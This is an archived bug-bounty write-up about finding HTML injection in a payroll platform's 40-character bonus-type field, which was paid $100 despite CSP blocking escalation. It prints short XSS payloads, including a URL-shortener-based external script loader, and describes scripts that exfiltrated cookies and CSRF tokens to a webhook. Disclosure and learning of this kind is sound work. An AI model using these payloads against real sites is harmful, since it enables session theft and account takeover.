# HTML Injection, CSP Roadblocks & a $100 Win

- **Source URL:** https://sarv3shxploit.medium.com/html-injection-csp-roadblocks-a-100-win-d6abf1ca986e?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20261117120204/https://sarv3shxploit.medium.com/html-injection-csp-roadblocks-a-100-win-d6abf1ca986e
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10611 (id 10611)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# HTML Injection, CSP Roadblocks & a $100 Win

Sometimes bug hunting is all about expectations vs reality. I went in thinking I’d found a **reflected XSS**, but in the end, it got classified as **HTML Injection**. The twist? I still walked away with a bounty. Here’s the story.

**The Setup**

While testing a payroll platform’s bonus setup page, I noticed a text input for adding a new “bonus type.”

- Max length: **40 characters**
- Reflected back into the page after submission

To a hacker’s eyes, that field was practically whispering: *“Inject here.”*

**Breaking the 40-Character Barrier**

Before I jumped straight into script injections, I started with some harmless (but fun) HTML tests just to confirm the input was actually reflecting back. Classic stuff like:

`<marquee>hacked by sarv3sh!!!</marquee>`
Next, I leveled it up with a more serious test \<script>:

`<script>alert(document.domain)</script>`
But with just 40 characters to work with, I couldn’t just drop a big fat `<script>` tag. So here’s what I did:

- Created two malicious JS payloads and hosted them on GitHub.
- One to steal **cookies**
- Another to steal **CSRF tokens**
- Served them via **jsDelivr CDN**
- Shortened the URLs with **rb.gy** so they’d fit under 40 characters.

Final payload looked like this:

`<script src=//rb.gy/ei$$$d></script>`
When injected into the input field, the payload executed and exfiltrated sensitive data to my webhook. At this point, I was feeling pretty good about my bug.

**The Security Team’s Verdict**

## Get Sarv3shxploit’s stories in your inbox

Join Medium for free to get updates from this writer.

When I submitted the report, the security team responded quickly and professionally. Their analysis:

- My payload did execute on submission.
- ❌ But it didn’t persist after a page refresh.
- ❌ CSP (Content Security Policy) was preventing further damage.
- ✅ Technically, it was **HTML Injection** and not full-blown reflected XSS.

So while I saw script execution in my PoC, they classified it as a **low severity HTML Injection** instead of XSS.

## My Attempts to Escalate 🧑💻

Of course, I wasn’t going to stop there. I tried:

- CSP bypasses using whitelisted domains
- Obfuscating payloads
- Testing if stored `<script>` tags could execute in other contexts.

But the company’s CSP was pretty strong. Redirects from shorteners like rb.gy weren’t whitelisted. Inline scripts? Blocked. External non-whitelisted scripts? Blocked. And the biggest roadblock? That 40-character input limit. It cut off a lot of creative payload attempts I would’ve loved to try for bypassing CSP.

End result: I couldn’t escalate it beyond HTML Injection.

**Why They Still Paid?** 💰

You might wonder: *“If it didn’t turn into full XSS, why did they pay?”*

The answer is simple:

- The application was **storing unsanitized** **<script>**
 **tags**.
- Those tags were **reflected back** into the DOM.
- If reused in another context (like `.innerHTML`), it **could** have become exploitable.

Security teams know that today’s harmless HTML Injection can become tomorrow’s critical XSS if that input gets reused somewhere else. Better safe than sorry.

## The Outcome 🎉

- Final classification: **HTML Injection**
- Severity: **Low**
- Reward: **$100**

Not the reflected XSS win I was hoping for, but hey, this is my first bounty! And honestly, the learning experience was worth even more.

Thanks for reading! If you enjoyed this writeup, drop a follow. More Writeups coming soon! 👊

## Connect with Me

**Linkedin**: [www.linkedin.com/in/sarvesh-mishra-4096922aa](http://www.linkedin.com/in/sarvesh-mishra-4096922aa)

**X**: [x.com/Sarv3shxploit](https://x.com/Sarv3shxploit)

#BugBounty #WebSecurity #XSS #HTMLInjection #EthicalHacking #CyberSecurity #BugBountyTips
